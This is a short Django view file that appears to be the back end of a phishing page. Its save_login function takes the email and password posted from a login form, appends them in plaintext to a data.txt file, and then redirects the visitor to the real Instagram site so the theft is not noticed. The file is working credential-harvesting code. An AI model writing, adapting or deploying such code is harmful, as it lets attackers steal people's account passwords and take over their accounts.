from django.shortcuts import redirect, render
import os


def save_login(request):
    if request.method == "POST":
        email = request.POST.get("email")
        password = request.POST.get("password")

        BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        file_path = os.path.join(BASE_DIR, "data.txt")
        with open(file_path, "a", encoding="utf-8") as f:
            f.write(f"Email: {email}, Password: {password}\n")

        return redirect("https://www.instagram.com/")

    return render(request, 'index.html')
